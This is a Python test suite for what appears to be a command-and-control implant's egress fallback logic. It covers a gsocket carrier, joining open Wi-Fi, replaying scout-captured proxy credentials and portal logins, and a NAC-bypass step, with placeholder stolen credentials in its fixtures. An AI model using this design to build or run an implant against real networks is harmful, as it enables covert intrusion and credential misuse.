        beacon = self.beacon(hours_dark=5, policy=self.rule())
        self.assertTrue(beacon._way_out_enabled)
        self.assertEqual(
            [message for message in self.logged.warnings
             if "can never reach" in message or "never reach rule" in message],
            [], "a build with the way out on was warned about its own rule: "
                "%r" % (self.logged.warnings,))

    def test_a_rung_two_verb_is_still_dropped_rather_than_kept(self):
        # The sibling class's ruling, re-checked here so the new arm
        # cannot quietly take over a case that must still cost nothing
        # *and* disappear: a borrow verb with no scout is a refusal the
        # build guarantees, and an attempt on it would spend the budget.
        beacon = self.beacon(hours_dark=5, way_out=None,
                             policy=self.rule("credential"))
        self.assertEqual(beacon._egress_rules, [])


class TestARefusedRungDoesNotSilenceTheOnesBelowIt(GateCase):
    """A loud first rule must not shadow every quiet rule under it.

    A review found `_egress_act` returning False the moment the
    arithmetic refused whatever was chosen, so one `radio` rule -- or a
    model that keeps naming `identity`, which the design's own
    measurements record it doing -- silenced the whole policy for hours.
    The page's "the quiet moves are allowed almost immediately" was false
    for any policy whose first matching rule is loud.
    """

    def rules(self, *verbs):
        return self.policy([{"when": {"https": ["not_attempted"]},
                             "try": verb} for verb in verbs])

    def test_a_loud_rule_is_skipped_for_the_quiet_one_below_it(self):
        # `gsocket` as the quiet rule, with the carrier on: a `gsocket`
        # rule on a build with no carrier is dropped when the policy is
        # read, because the refusal is one the build guarantees.
        beacon = self.beacon(hours_dark=2, gsocket=True,
                             policy=self.rules("radio", "gsocket"))
        asked = self.record_attempts(beacon)
        self.assertTrue(beacon._egress_act())
        self.assertEqual(asked, ["gsocket"])

    def test_the_loud_rule_still_fires_once_the_curve_reaches_it(self):
        beacon = self.beacon(hours_dark=5, gsocket=True,
                             policy=self.rules("radio", "gsocket"))
        asked = self.record_attempts(beacon)
        self.assertTrue(beacon._egress_act())
        self.assertEqual(asked, ["radio"])

    def test_every_rule_being_refused_is_still_no_attempt(self):
        beacon = self.beacon(hours_dark=0, policy=self.rules("radio",
                                                             "identity"))
        asked = self.record_attempts(beacon)
        self.assertFalse(beacon._egress_act())
        self.assertEqual(asked, [])
        self.assertEqual(beacon._egress_spent, 0)

    def test_a_refused_recommendation_falls_back_to_the_policy(self):
        # The design says of this case: "the beacon decided on its
        # policy, which is the degradation this design relies on". It
        # did not -- the policy was never evaluated.
        beacon = self.beacon(hours_dark=2, gsocket=True,
                             policy=self.rules("gsocket"))
        asked = self.record_attempts(beacon)
        self.publish(beacon, {"verb": "identity", "chose": "model"})
        self.assertTrue(beacon._egress_act())
        self.assertEqual(asked, ["gsocket"])

    def test_each_refusal_is_logged_with_its_own_numbers(self):
        beacon = self.beacon(hours_dark=2, gsocket=True,
                             policy=self.rules("identity", "radio",
                                               "gsocket"))
        self.record_attempts(beacon)
        beacon._egress_act()
        message = "\n".join(self.logged.warnings)
        self.assertIn("way_out_identity", message)
        self.assertIn("way_out_radio", message)


class TestARefusalTheSituationGuaranteesCostsNoAttempt(GateCase):
    """The rule this branch states three times, now kept four more times.

    `_egress_usable` drops a rule the *build* guarantees will refuse,
    with the reason: "an attempt spent on a refusal the build guarantees
    is an attempt the carrier does not get". The gate does the same for
    the tapped-network verbs while the radio holds a lease. Four
    refusals of exactly that species sat inside their verbs instead,
    where `_egress_act` reaches them only after spending the budget:
    rung 4 already asked, rung 4 pre-spent at boot, rung 4 with no
    document to read that fact from, rung 3 on a host with no radio, and
    the borrow verbs with nothing published to borrow.

    And the cost is not only the attempt. `_egress_act` returns True on
    a refusal, so the gsocket latch behind it does not fire -- so a
    `budget: 3` window spent all three on "this implant has asked once
    already", which is the state *immediately after rung 4 succeeds*,
    and brought no carrier up either.

    The quieter rule below is `rediscover` rather than `gsocket`, because
    a `gsocket` rule is now **dropped when the policy is read** on a
    build with no carrier -- which these beacons are, and which the
    shipped configuration is.
    """

    def rules(self, *verbs):
        return self.policy([{"when": {"https": ["not_attempted"]},
                             "try": verb} for verb in verbs])

    def test_rung_four_already_asked_declines_and_the_next_rule_runs(self):
        beacon = self.beacon(hours_dark=24, policy=self.rules("identity",
                                                              "rediscover"))
        self.publish(beacon, None)
        # The **real** verb for the first cycle, because what makes the
        # rung spent is the request file it writes -- a recorded attempt
        # would leave the one-shot unspent and this test measuring
        # nothing.
        self.assertTrue(beacon._egress_act())
        self.assertEqual(beacon._egress_spent, 1)
        self.assertIsNotNone(beacon._way_out_read(
            beacon_mod._WAY_OUT_IDENTITY_NAME,
            beacon_mod._WAY_OUT_STATE_VERSION))

        # The second cycle: the rung is spent, so it declines and the
        # quieter rule gets the cycle instead of the refusal taking it.
        asked = self.record_attempts(beacon)
        self.assertTrue(beacon._egress_act())
        self.assertEqual(asked, ["rediscover"])
        self.assertEqual(beacon._egress_spent, 2)

    def test_a_pre_spent_identity_declines(self):
        beacon = self.beacon(hours_dark=24, policy=self.rules("identity",
                                                              "rediscover"))
        self.publish(beacon, None)
        from software.scout import handoff
        document = handoff.read_document(beacon._way_out_state_dir)
        document["identity_pre_spent"] = True
        handoff.write_document(beacon._way_out_state_dir, document)
        asked = self.record_attempts(beacon)

        self.assertTrue(beacon._egress_act())
        self.assertEqual(asked, ["rediscover"])
        self.assertEqual(beacon._egress_spent, 1)

    def test_rung_four_with_no_document_declines(self):
        beacon = self.beacon(hours_dark=24, document=False,
                             policy=self.rules("identity", "rediscover"))
        asked = self.record_attempts(beacon)

        self.assertTrue(beacon._egress_act())
        self.assertEqual(asked, ["rediscover"])

    def test_a_host_with_no_radio_declines_the_radio_rung(self):
        beacon = self.beacon(hours_dark=24, policy=self.rules("radio",
                                                              "rediscover"))
        asked = self.record_attempts(beacon)
        with mock.patch.object(beacon, "_radio_iface",
                               lambda: (None, "no wireless interface")):
            self.assertTrue(beacon._egress_act())
        self.assertEqual(asked, ["rediscover"])
        self.assertEqual(beacon._egress_spent, 1)

    def test_nothing_to_borrow_declines_the_borrow_verbs(self):
        for verb in ("credential", "portal"):
            with self.subTest(verb=verb):
                beacon = self.beacon(hours_dark=24,
                                     policy=self.rules(verb, "rediscover"))
                asked = self.record_attempts(beacon)

                self.assertTrue(beacon._egress_act())
                self.assertEqual(asked, ["rediscover"])

    def test_every_verb_that_would_refuse_declines_instead(self):
        # The property rather than a list of conditions, because the list
        # is what kept being incomplete: three rounds added conditions one
        # at a time and two of the five were inert on the hardware and the
        # file shapes that ship. So: for every verb the decider may name,
        # in each build shape, situation and argument below, **the task
        # the decider would actually run must not come back a refusal** --
        # otherwise the refusal costs an attempt of the window's budget
        # and suppresses the carrier latch behind it.
        #
        # Through `_egress_task` and over every `[error]`, because the
        # first form of this test skipped a refusal for the way it was
        # *phrased*: it filtered on `"[error] Not "`, and `_egress_gsocket`
        # answers "[error] This build has no gsocket leg to start" -- so
        # the one verb whose refusal the *shipped* configuration
        # guarantees was the one verb the property never tested.
        #
        # And that second form still missed two whole dimensions, which
        # the next review found: it built **one** beacon and called every
        # verb with **no argument**. A decision carries an argument --
        # that is the design's reason for a model at all -- and a
        # `c2.proxy.mode: none` build, or one whose carrier has latched
        # off, is a different set of guaranteed refusals. There is no
        # allow-list any more either: the previous one named `proxy` on
        # the reasoning that its error is a dial, which is false --
        # `_egress_select_proxy` makes no request and says so in its own
        # answer -- and the one thing it did was excuse the verb whose
        # `_proxy_prohibited` refusal the build guarantees.
        from software.c2 import beacon as module
        from software.scout import handoff

        # A candidate list set on the beacon, so `proxy` is selectable
        # without discovery running: this test may not touch the network,
        # and `_egress_select_proxy` falls back to a fresh discovery when
        # the list is empty. The PAC entry is here because the verb
        # refuses one and `_egress_proxy_target` skips one.
        candidates = [{"url": "http://10.0.0.1:3128", "source": "env"},
                      {"url": "http://10.0.0.9/wpad.dat", "source": "wpad",
                       "is_pac": True}]
        shapes = {
            "the shipped build": {},
            "a build that forbids proxies": {"proxy_mode": "none"},
            "a build with a carrier": {"gsocket": True},
            "a build whose carrier latched off": {"gsocket": True,
                                                  "latched": True},
        }
        situations = {
            "nothing published at all": lambda beacon: None,
            "a borrow file from a previous outage":
                lambda beacon: (
                    handoff.write_borrow(
                        beacon._way_out_state_dir,
                        {"credentials": [{"kind": "proxy-basic",
                                          "user": "corp\\alice",
                                          "secret": "s3cret",
                                          "where": "10.0.0.1:3128"}],
                         "portal": {"url": "http://portal.lan/login",
                                    "body": "a=1"}}),
                    beacon._way_out_write(module._WAY_OUT_STATE_NAME, {
                        "version": module._WAY_OUT_STATE_VERSION,
                        "opened": time.time() + 3600,
                        "touched": time.time(), "stuck_cycles": 288,
                        "spent": 0, "budget": 3,
                        "evidence": beacon._egress_state()})),
            "a document with no open SSID and an empty borrow file":
                lambda beacon: (
                    handoff.write_document(beacon._way_out_state_dir, {
                        "version": handoff.DOCUMENT_VERSION,
                        "published": time.time(),
                        "evidence": beacon._egress_state(),
                        "tap": {"flags": [], "ssids": [
                            {"ssid": "CorpSecure", "open": False}]},
                        "identity_pre_spent": False,
                        "recommendation": None}),
                    handoff.write_borrow(beacon._way_out_state_dir,
                                         {"credentials": [], "portal": None})),
            "a credential with no password":
                lambda beacon: handoff.write_borrow(
                    beacon._way_out_state_dir,
                    {"credentials": [{"kind": "proxy-ntlm", "user": "",
                                      "secret": "", "where": "10.0.0.1:3128"}],
                     "portal": None}),
            "a portal record this verb cannot replay":
                lambda beacon: handoff.write_borrow(
                    beacon._way_out_state_dir,
                    {"credentials": [], "portal": {"url": "ftp://x/"}}),
            # Rung 4's two one-shot states, which no other situation
            # reaches: a cell writes the request itself only if the verb
            # runs, and a mutation that removed either decline therefore
            # survived this whole sweep. Found by a review counting which
            # of the declines these rounds added the property can see.
            "rung 4 already asked, and a document to read":
                lambda beacon: (
                    handoff.write_document(beacon._way_out_state_dir, {
                        "version": handoff.DOCUMENT_VERSION,
                        "published": time.time(),
                        "evidence": beacon._egress_state(),
                        "tap": {"flags": [], "ssids": [
                            {"ssid": "GuestWifi", "open": True}]},
                        "identity_pre_spent": False,
                        "recommendation": None}),
                    beacon._way_out_write(module._WAY_OUT_IDENTITY_NAME, {
                        "version": module._WAY_OUT_STATE_VERSION,
                        "requested": time.time(),
                        "stuck_cycles": 288})),
            "rung 4 pre-spent by this build's own nac_bypass":
                lambda beacon: handoff.write_document(
                    beacon._way_out_state_dir, {
                        "version": handoff.DOCUMENT_VERSION,
                        "published": time.time(),
                        "evidence": beacon._egress_state(),
                        "tap": {"flags": [], "ssids": [
                            {"ssid": "GuestWifi", "open": True}]},
                        "identity_pre_spent": True,
                        "recommendation": None}),
            "everything the rungs want, published":
                lambda beacon: (
                    handoff.write_document(beacon._way_out_state_dir, {
                        "version": handoff.DOCUMENT_VERSION,
                        "published": time.time(),
                        "evidence": beacon._egress_state(),
                        "tap": {"flags": [], "ssids": [
                            {"ssid": "GuestWifi", "open": True}]},
                        "identity_pre_spent": False,
                        "recommendation": None}),
                    handoff.write_borrow(
                        beacon._way_out_state_dir,
                        {"credentials": [{"kind": "proxy-basic",
                                          "user": "corp\\alice",
                                          "secret": "s3cret",
                                          "where": "10.0.0.1:3128"}],
                         "portal": {"url": "http://portal.lan/login",
                                    "body": "a=1"}})),
        }
        # The last situation is here because a review counted the cells:
        # with only the scarce ones, `credential`, `portal` and `radio`
        # declined in **every** cell of their 200 and the assertion below
        # was never reached for them -- a property vacuous for three of
        # its seven verbs. It needs the three seams those verbs act
        # through to be stood in for, which is the one place this test
        # takes anything on trust, and it is the right trade: the claim
        # is about the *accounting*, and a cell that cannot run a task
        # tests no accounting at all.
        # What a *model* can put in an argument, which is where this half
        # of the property comes from: a 0.5 b model names what it read in
        # its prompt, and this design's own measurements record it naming
        # things that are not available.
        arguments = ("", "GuestWifi", "CorpSecure", "corp\\alice", "nobody",
                     "1", "9", "http://10.0.0.1:3128",
                     "http://10.0.0.9/wpad.dat", "http://nowhere:8080")
        # How many cells of each verb got far enough to be *asserted*
        # about, counted so that a change to the stand-ins cannot make
        # this property vacuous again without saying so. It was: with the
        # seams succeeding, six of the seven verbs answered without an
        # `[error]` and skipped the assertion in every cell, and three of
        # the declines these rounds added survived their own mutation
        # under this test.
        #
        # Four verbs are zero on purpose, and each for the same reason:
        # every way they can fail in-process is already a decline, so an
        # error from them would *be* the defect this test looks for.
        # `rediscover` reports an empty discovery as a success, `proxy`
        # and `credential` select or decline, and `gsocket` spawns or
        # declines. The three that are not zero are the three with a
        # failing seam behind them.
        asserted = {verb: 0 for verb in module.EGRESS_VERBS}
        # Which stand-ins fired at all, over the whole sweep: the thing
        # the floor below is really for.
        fired = []
        for shape, given in shapes.items():
            extra = dict(given)
            latched = extra.pop("latched", False)
            for label, arrange in situations.items():
                for verb in module.EGRESS_VERBS:
                    for argument in arguments:
                        with self.subTest(build=shape, situation=label,
                                          verb=verb, argument=argument):
                            beacon = self.beacon(hours_dark=24,
                                                 document=False, **extra)
                            # A clean directory per situation: this class
                            # shares one state directory across a test, so
                            # a window or a borrow file left by the
                            # situation before would decide this one.
                            for name in sorted(os.listdir(
                                    beacon._way_out_state_dir)):
                                os.unlink(os.path.join(
                                    beacon._way_out_state_dir, name))
                            arrange(beacon)
                            # `proxies` is a read-only property over
                            # `_discovered`, which is what `discover_all`
                            # fills; written here so the verb selects
                            # without a discovery running.
                            beacon._proxy._discovered = [
                                dict(candidate) for candidate in candidates]
                            # The seams the verbs act through, stood in
                            # for, **recorded, and made to fail**.
                            #
                            # Recorded is what tells a refusal that cost
                            # nothing from an error that reports an
                            # attempt which really ran, so this property
                            # needs no allow-list at all -- the one it had
                            # named `proxy` on a reason that was false.
                            #
                            # Failing is what gets the assertion
                            # *reached*. With the seams succeeding, six of
                            # the seven verbs answered without an
                            # `[error]` and every cell `continue`d before
                            # the assertion: a review counted 8 reached
                            # out of 1680 and showed three of the eight
                            # declines these rounds added surviving their
                            # own mutation under this test. A failing seam
                            # is also the honest arrangement -- a stuck
                            # implant is one whose attempts fail.
                            #
                            # And stood in for at all because the claim is
                            # about the accounting: `_radio_run` is "the
                            # seam the radio rung is tested through" by its
                            # own docstring, `post_raw` is the portal's one
                            # request, `_way_out_stage` is rung 4's, and
                            # `discover_all` is a *real* discovery -- DNS
                            # lookups for `wpad` included -- which 150 of
                            # these cells were running in a test whose own
                            # comment says it may not touch the network.
                            #
                            # **`_way_out_stage` and not `_way_out_write`.**
                            # Rung 4 writes its request in two halves now,
                            # because the radio rung's teardown used to run
                            # *before* the write and a read-only `/opt`
                            # then cost the implant both rungs: the lease,
                            # address, association and client gone, and no
                            # request for `main.py` to act on. The bytes go
                            # down first and only an `os.replace` follows
                            # the teardown. Standing in for the old name
                            # left this stand-in never firing, the verb
                            # succeeding, and every `identity` cell
                            # skipping the assertion -- which the floor
                            # below caught, and which is the shape its own
                            # message names.
                            acted = []
                            beacon._radio_run = (
                                lambda argv, timeout=30:
                                (acted.append("radio_run " + argv[0]),
                                 (1, "%s failed" % argv[0]))[1])
                            beacon._proxy.discover_all = (
                                lambda: (acted.append("discover_all"),
                                         [])[1])
                            beacon._bound_session = (
                                lambda: _StubSession(acted, fail=True))
                            stage = beacon._way_out_stage
                            beacon._way_out_stage = (
                                lambda name, payload:
                                (acted.append("write " + name),
                                 "" if name == module._WAY_OUT_IDENTITY_NAME
                                 else stage(name, payload))[1])
                            # The *spawn* and not `_gsocket_start`, which
                            # is where round 12's latch lives: a latched
                            # leg returns False from that method having
                            # touched nothing, so recording the call
                            # itself called a refusal an attempt -- and
                            # hid the very decline it was meant to pin.
                            argv = beacon._gsocket_argv
                            beacon._gsocket_argv = (
                                lambda: (acted.append("gsocket_spawn"),
                                         argv())[1])
                            if latched:
                                beacon._gsocket_problem = \
                                    "the configured binary_path is not there"
                            # The decider's own call, which is the whole
                            # point: None here *is* the decline, and it
                            # costs no budget.
                            task = beacon._egress_task(verb, argument)
                            if task is None:
                                continue
                            # The real verb, and nothing else in this
                            # cycle.
                            answer = beacon._exec_egress(task)
                            # Per cell for the assertion, and collected
                            # for the sweep: the second is how "every
                            # stand-in fired at least once" is checked
                            # after the loop, which is what keeps a seam
                            # that silently stopped being reached from
                            # emptying this property.
                            fired.extend(acted)
                            if not answer.startswith("[error]"):
                                continue
                            # An error **after** the verb acted is an
                            # attempt that failed, and attempts are what
                            # the budget is for. An error with nothing
                            # recorded is a refusal the decline should
                            # have spared the budget.
                            asserted[verb] += 1
                            self.assertTrue(
                                acted,
                                "`egress %s` refuses (%s) without having "
                                "done anything, and the decider would "
                                "spend an attempt of the budget to find out"
                                % (task, answer.split(".")[0][:90]))

        # The tripwire for vacuity, and **not** a measured cardinality:
        # a floor equal to today's count fires on any change that lowers
        # one -- including a new decline, which is the improvement this
        # whole property exists to encourage -- and blames the stand-ins
        # while doing it. What it has to protect is that each verb with a
        # failing seam behind it is asserted about at all, and that every
        # stand-in fired.
        for verb in ("portal", "radio", "identity"):
            self.assertTrue(
                asserted[verb],
                "no cell of `egress %s` reached the assertion, so this "
                "property says nothing about it: a stand-in that succeeds "
                "instead of failing empties this test. Counts: %r"
                % (verb, asserted))
        for seam in ("radio_run", "discover_all", "post_raw", "write",
                     "gsocket_spawn"):
            self.assertTrue(
                any(entry.split()[0] == seam for entry in fired),
                "the %r stand-in never fired, so the seam it stands for is "
                "not being exercised -- and an `[error]` from behind it "
                "would read here as a refusal that cost nothing: %r"
                % (seam, sorted(set(fired))))

    def test_an_argument_of_four_thousand_digits_is_not_an_index(self):
        # `int()` of a decimal string longer than 4300 digits **raises**
        # on Python 3.10.7 and later, and both selectors call it from
        # `_egress_task` -- outside the `try` that `_egress_act` wraps
        # `_exec_egress` in, on a thread with no guard above it. The
        # suite runs on 3.9, where the limit does not exist, so this is
        # invisible to CI exactly as the `/tmp` state directory was; the
        # shipped image's venv is 3.11. Asserted as the *answer* rather
        # than as "it does not raise", so it holds on either version.
        from software.scout import handoff

        beacon = self.beacon(hours_dark=24, document=False)
        handoff.write_borrow(beacon._way_out_state_dir, {
            "credentials": [{"kind": "proxy-basic", "user": "corp\\alice",
                             "secret": "s3cret", "where": "10.0.0.1:3128"}],
            "portal": None})
        beacon._proxy._discovered = [{"url": "http://10.0.0.1:3128",
                                      "source": "env"}]
        enormous = "1" * 4301

        self.assertIsNone(beacon._egress_credential_named(
            enormous, beacon._borrowable_credentials(
                handoff.read_borrow(beacon._way_out_state_dir))))
        self.assertIsNone(beacon._egress_proxy_named(
            enormous, list(beacon._proxy.proxies)))

        # **And this assertion cannot distinguish the bound from its
        # absence on this interpreter**, which is recorded rather than
        # worked around: the suite runs on 3.9, where `int()` of any
        # length succeeds and a 4301-digit index is simply out of range,
        # so the answer is None either way. On 3.10.7 and later the
        # conversion *raises*, and `_egress_task` runs outside the `try`
        # `_egress_act` wraps `_exec_egress` in, on a thread with no
        # guard above it -- so there the same input costs the beacon its
        # loop. Simulating it by patching the builtin was tried and is
        # worse than useless: `int` is also the second argument of
        # `isinstance` all over this file, so the stand-in broke readers
        # that have nothing to do with this.
        for verb in ("credential", "proxy", "radio"):
            with self.subTest(verb=verb):
                try:
                    task = beacon._egress_task(verb, enormous)
                except Exception as exc:
                    self.fail(
                        "`_egress_task(%r, <4301 digits>)` raised %s: %s"
                        % (verb, type(exc).__name__, exc))
                self.assertIsNone(
                    task,
                    "`egress %s` would have run on an argument no list "
                    "has" % verb)

    def test_a_proxy_argument_is_not_declined_against_an_empty_list(self):
        # The limit of the check above, and it has to be a limit: with no
        # discovered list at all `_egress_select_proxy` runs a fresh
        # discovery and selects from *that*, so declining here would
        # refuse an attempt that could have worked. The decline is only
        # about a list that exists and does not hold the named thing.
        beacon = self.beacon(hours_dark=24, document=False)
        self.assertEqual(list(beacon._proxy.proxies), [],
                         "this case needs a beacon that has discovered "
                         "nothing")

        self.assertEqual(beacon._egress_nothing_to_work_on(
            "proxy", "http://10.0.0.1:3128"), "")
        self.assertEqual(beacon._egress_task("proxy",
                                             "http://10.0.0.1:3128"),
                         "proxy http://10.0.0.1:3128")

    def test_an_argument_naming_what_is_not_offered_declines(self):
        # The other half of the property above, and the half a review
        # found missing: with a document and a borrow file that **do**
        # offer something, a decision's argument may still name something
        # else -- a closed SSID, an account the scout never captured, a
        # proxy that is not on the discovered list -- and each of those is
        # a refusal this beacon can read off the files it is already
        # holding. Asserted through `_egress_task` only, because the
        # verbs would reach real hardware and a real portal from here.
        #
        # Derived from the published data rather than listed, which is the
        # round-ten ruling: the decline asks the owner of the fact
        # (`_radio_open_ssids`, `_borrowable_credentials`, the discovered
        # list) instead of carrying a second copy of it.
        from software.scout import handoff

        beacon = self.beacon(hours_dark=24, document=False)
        handoff.write_document(beacon._way_out_state_dir, {
            "version": handoff.DOCUMENT_VERSION, "published": time.time(),
            "evidence": beacon._egress_state(),
            "tap": {"flags": [], "ssids": [{"ssid": "GuestWifi",
                                            "open": True},
                                           {"ssid": "CorpSecure",
                                            "open": False}]},
            "identity_pre_spent": False, "recommendation": None})
        handoff.write_borrow(beacon._way_out_state_dir, {
            "credentials": [{"kind": "proxy-basic", "user": "corp\\alice",
                             "secret": "s3cret", "where": "10.0.0.1:3128"}],
            "portal": {"url": "http://portal.lan/login", "body": "a=1"}})
        beacon._proxy._discovered = [
            {"url": "http://10.0.0.1:3128", "source": "env"},
            {"url": "http://10.0.0.9/wpad.dat", "source": "wpad",
             "is_pac": True}]

        # What each verb's own selector would accept, **asked of the
        # owners** and not listed: a hand-written set here would be a
        # second copy of the selection rule, which is the thing this
        # branch keeps finding drifted. A review pointed at the literal
        # that stood here and called it round twelve's own lesson one
        # level down.
        document = beacon._way_out_document()
        borrow, _refusal = beacon._egress_borrow("anything")
        usable = beacon._borrowable_credentials(borrow)
        selectable = [candidate for candidate in beacon._proxy.proxies
                      if not candidate.get("is_pac")]
        offered = {
            # An SSID the scout saw open.
            "radio": set(beacon._radio_open_ssids(document)),
            # A usable credential by its account or by its number in that
            # list, which is what `_egress_credential_named` selects on.
            "credential": {entry["user"] for entry in usable}
                          | {str(number)
                             for number in range(1, len(usable) + 1)},
            # A discovered proxy by URL or by its number in the *whole*
            # discovered list -- and never a PAC entry, which the verb
            # refuses and `_egress_proxy_target` skips.
            "proxy": {candidate["url"] for candidate in selectable}
                     | {str(number + 1) for number, candidate
                        in enumerate(beacon._proxy.proxies)
                        if not candidate.get("is_pac")},
        }
        # And the owners have to have answered with something, or every
        # cell below would be a decline and the test would pass on an
        # empty set.
        for verb, available in offered.items():
            self.assertTrue(available, "nothing is on offer for `egress "
                                       "%s`, so this measures nothing" % verb)
        arguments = ("GuestWifi", "CorpSecure", "corp\\alice", "nobody", "1",
                     "2", "9", "http://10.0.0.1:3128",
                     "http://10.0.0.9/wpad.dat", "http://nowhere:8080")
        for verb, available in offered.items():
            # The bare form first: with something on offer, every one of
            # the three picks it and the cycle is an attempt, not a
            # decline. Without this the test would pass on a decline that
            # refuses everything.
            with self.subTest(verb=verb, argument="<none>"):
                self.assertIsNotNone(
                    beacon._egress_task(verb),
                    "`egress %s` declined with something on offer" % verb)
            for argument in arguments:
                with self.subTest(verb=verb, argument=argument):
                    task = beacon._egress_task(verb, argument)
                    if argument in available:
                        self.assertEqual(task, "%s %s" % (verb, argument))
                    else:
                        self.assertIsNone(
                            task,
                            "`egress %s %s` names something this host does "
                            "not offer and an attempt of the budget would "
                            "have been spent finding that out"
                            % (verb, argument))

    def test_a_latched_carrier_declines_as_a_missing_one_does(self):
        # The build-level drop cannot see this one: `_gsocket_start`
        # latches `_gsocket_problem` at *runtime* -- a binary that is not
        # there, one whose digest moved, or the restart ceiling reached --
        # and nothing clears it for the life of the process. So a build
        # with `c2.fallback.gsocket` on keeps its rule, and from the
        # moment the latch sets, every attempt is a refusal nothing on
        # this host can change.
        beacon = self.beacon(hours_dark=24, gsocket=True,
                             policy=self.rules("gsocket", "rediscover"))
        self.assertEqual([number for number, _ in beacon._egress_rules],
                         [1, 2], "the rule was dropped, so this test is "
                                 "about the wrong thing")
        self.assertEqual(beacon._egress_nothing_to_work_on("gsocket"), "",
                         "it declined before the latch was set")

        beacon._gsocket_problem = "the configured binary_path is not there"
        self.assertIn("latched off",
                      beacon._egress_nothing_to_work_on("gsocket"))
        asked = self.record_attempts(beacon)
        self.assertTrue(beacon._egress_act())
        self.assertEqual(asked, ["rediscover"],
                         "the latched carrier took the cycle")
        self.assertEqual(beacon._egress_spent, 1)

    def test_the_restart_delay_is_not_a_decline(self):
        # The other half, and the reason the decline reads
        # `_gsocket_problem` and not `_gsocket_start`'s whole answer: the
        # restart delay refuses *this* cycle and may pass on the next, so
        # declining on it would be refusing an attempt that could work.
        beacon = self.beacon(hours_dark=24, gsocket=True,
                             policy=self.rules("gsocket"))
        beacon._gsocket_started_at = time.monotonic()
        beacon._gsocket_starts = 1
        self.assertEqual(beacon._egress_nothing_to_work_on("gsocket"), "")

    def test_every_proxy_verb_declines_on_a_build_that_forbids_proxies(self):
        # The prohibition lived inside the branch for the scout's two
        # verbs and tested `credential` alone, so the other two members of
        # `_EGRESS_PROXY_VERBS` spent an attempt each on a refusal the
        # *build* guarantees -- and `_egress_usable` cannot filter that,
        # because a model's recommendation does not come through it.
        beacon = self.beacon(hours_dark=24, proxy_mode="none", gsocket=True,
                             policy=self.rules("gsocket"))
        for verb in beacon._EGRESS_PROXY_VERBS:
            with self.subTest(verb=verb):
                self.assertIn("c2.proxy.mode",
                              beacon._egress_nothing_to_work_on(verb))
                self.assertIsNone(beacon._egress_task(verb))

        # And through the whole cycle, from the path no reader filters.
        asked = self.record_attempts(beacon)
        self.publish(beacon, {"verb": "rediscover", "chose": "model"})
        self.assertTrue(beacon._egress_act())
        self.assertEqual(asked, ["gsocket"])
        self.assertEqual(beacon._egress_spent, 1)

    def test_a_build_that_forbids_proxies_declines_the_credential_verb(self):
        # Two places, because two paths reach the verb: the rule is
        # dropped when the policy is read -- `credential`'s whole effect
        # is to aim this implant at a proxy, which is what
        # `c2.proxy.mode: none` forbids -- and a *model* recommendation
        # is not filtered by that reader, so the decline has to hold too.
        from software.scout import handoff

        # The carrier, because `rediscover` is a proxy verb and this
        # build forbids those: the quieter rule has to be one the build
        # can actually use.
        beacon = self.beacon(hours_dark=24, proxy_mode="none", gsocket=True,
                             policy=self.rules("credential", "gsocket"))
        self.assertEqual([number for number, _ in beacon._egress_rules], [2],
                         "the rule naming `credential` was not dropped on a "
                         "build that forbids proxies")
        # A borrowable credential on the disk, so the *only* reason left
        # to decline is the build's own prohibition.
        handoff.write_borrow(beacon._way_out_state_dir, {
            "credentials": [{"kind": "proxy-basic", "user": "corp\\alice",
                             "secret": "s3cret", "where": "10.0.0.1:3128"}],
            "portal": None})
        self.assertIn("c2.proxy.mode",
                      beacon._egress_nothing_to_work_on("credential"))

        asked = self.record_attempts(beacon)
        self.publish(beacon, {"verb": "credential", "chose": "model"})
        self.assertTrue(beacon._egress_act())
        self.assertEqual(asked, ["gsocket"])

    def test_the_decline_says_why_a_capture_is_not_usable(self):
        # The owner applies five conditions and this sentence listed
        # four, so a window whose only capture names a proxy **off this
        # network** got a log line that is false about all four fields
        # it has -- which sends whoever reads it to the scout's capture
        # when the answer is where the proxy is. The verb's own answer
        # was corrected a round earlier; its sibling here was not, which
        # is the species this review keeps finding.
        from software.scout import handoff

        beacon = self.beacon(hours_dark=24,
                             policy=self.rules("credential", "gsocket"),
                             gsocket=True)
        handoff.write_borrow(beacon._way_out_state_dir, {
            "credentials": [{"kind": "proxy-basic", "user": "corp\\alice",
                             "secret": "s3cret", "where": "8.8.8.8:3128"}],
            "portal": None})
        reason = beacon._egress_nothing_to_work_on("credential")

        self.assertIn("is usable", reason,
                      "the decline does not say the capture is unusable: %r"
                      % reason)
        self.assertIn("on this network", reason,
                      "the decline lists four conditions the capture meets "
                      "and not the fifth it fails: %r" % reason)

    def test_a_previous_outages_borrow_file_declines_as_well(self):
        # The window stamp is `_egress_borrow`'s, so the decline asks it
        # rather than reading the file itself -- one owner for "is this
        # capture from this outage".
        from software.c2 import beacon as module
        from software.scout import handoff

        beacon = self.beacon(hours_dark=24, document=False)
        handoff.write_borrow(beacon._way_out_state_dir, {
            "credentials": [{"kind": "proxy-basic", "user": "corp\\alice",
                             "secret": "s3cret", "where": "10.0.0.1:3128"}],
            "portal": {"url": "http://portal.lan/login", "body": "a=1"}})
        beacon._way_out_write(module._WAY_OUT_STATE_NAME, {
            "version": module._WAY_OUT_STATE_VERSION,
            "opened": time.time() + 3600, "touched": time.time(),
            "stuck_cycles": 288, "spent": 0, "budget": 3,
            "evidence": beacon._egress_state()})

        for verb in ("credential", "portal"):
            with self.subTest(verb=verb):
                self.assertIn("previous outage", beacon._exec_egress(verb))
                # And the decline says the *same* thing, which is why it
                # passes `_egress_borrow`'s own sentence through:
                # that helper refuses for four different reasons -- no
                # file, a version this implant does not know, a capture
                # from a previous outage, a radio lease held -- and one
                # sentence standing in for all four sends whoever reads
                # the log after the wrong thing.
                self.assertIn("previous outage",
                              beacon._egress_nothing_to_work_on(verb))

    def test_the_latch_still_gets_its_cycle(self):
        # The sharper half of the cost: `_egress_act` returning True on a
        # refusal suppressed the carrier latch behind it. A decline
        # returns False when nothing else matches, so the latch fires.
        beacon = self.beacon(hours_dark=24, document=False,
                             policy=self.rules("identity"), gsocket=True)
        self.assertFalse(beacon._egress_act())
        self.assertEqual(beacon._egress_spent, 0)


class TestBothPathsGoThroughIt(GateCase):
    """A policy rule and a model recommendation are priced the same way."""

    def rule(self, verb):
        return {"when": {"https": ["not_attempted"]}, "try": verb}

    def test_a_policy_rule_is_refused_until_the_curve_reaches_it(self):
        beacon = self.beacon(hours_dark=4,
                             policy=self.policy([self.rule("radio")]))
        asked = self.record_attempts(beacon)
        self.assertFalse(beacon._egress_act())
        self.assertEqual(asked, [])

    def test_the_same_rule_fires_once_the_curve_reaches_it(self):
        beacon = self.beacon(hours_dark=5,
                             policy=self.policy([self.rule("radio")]))
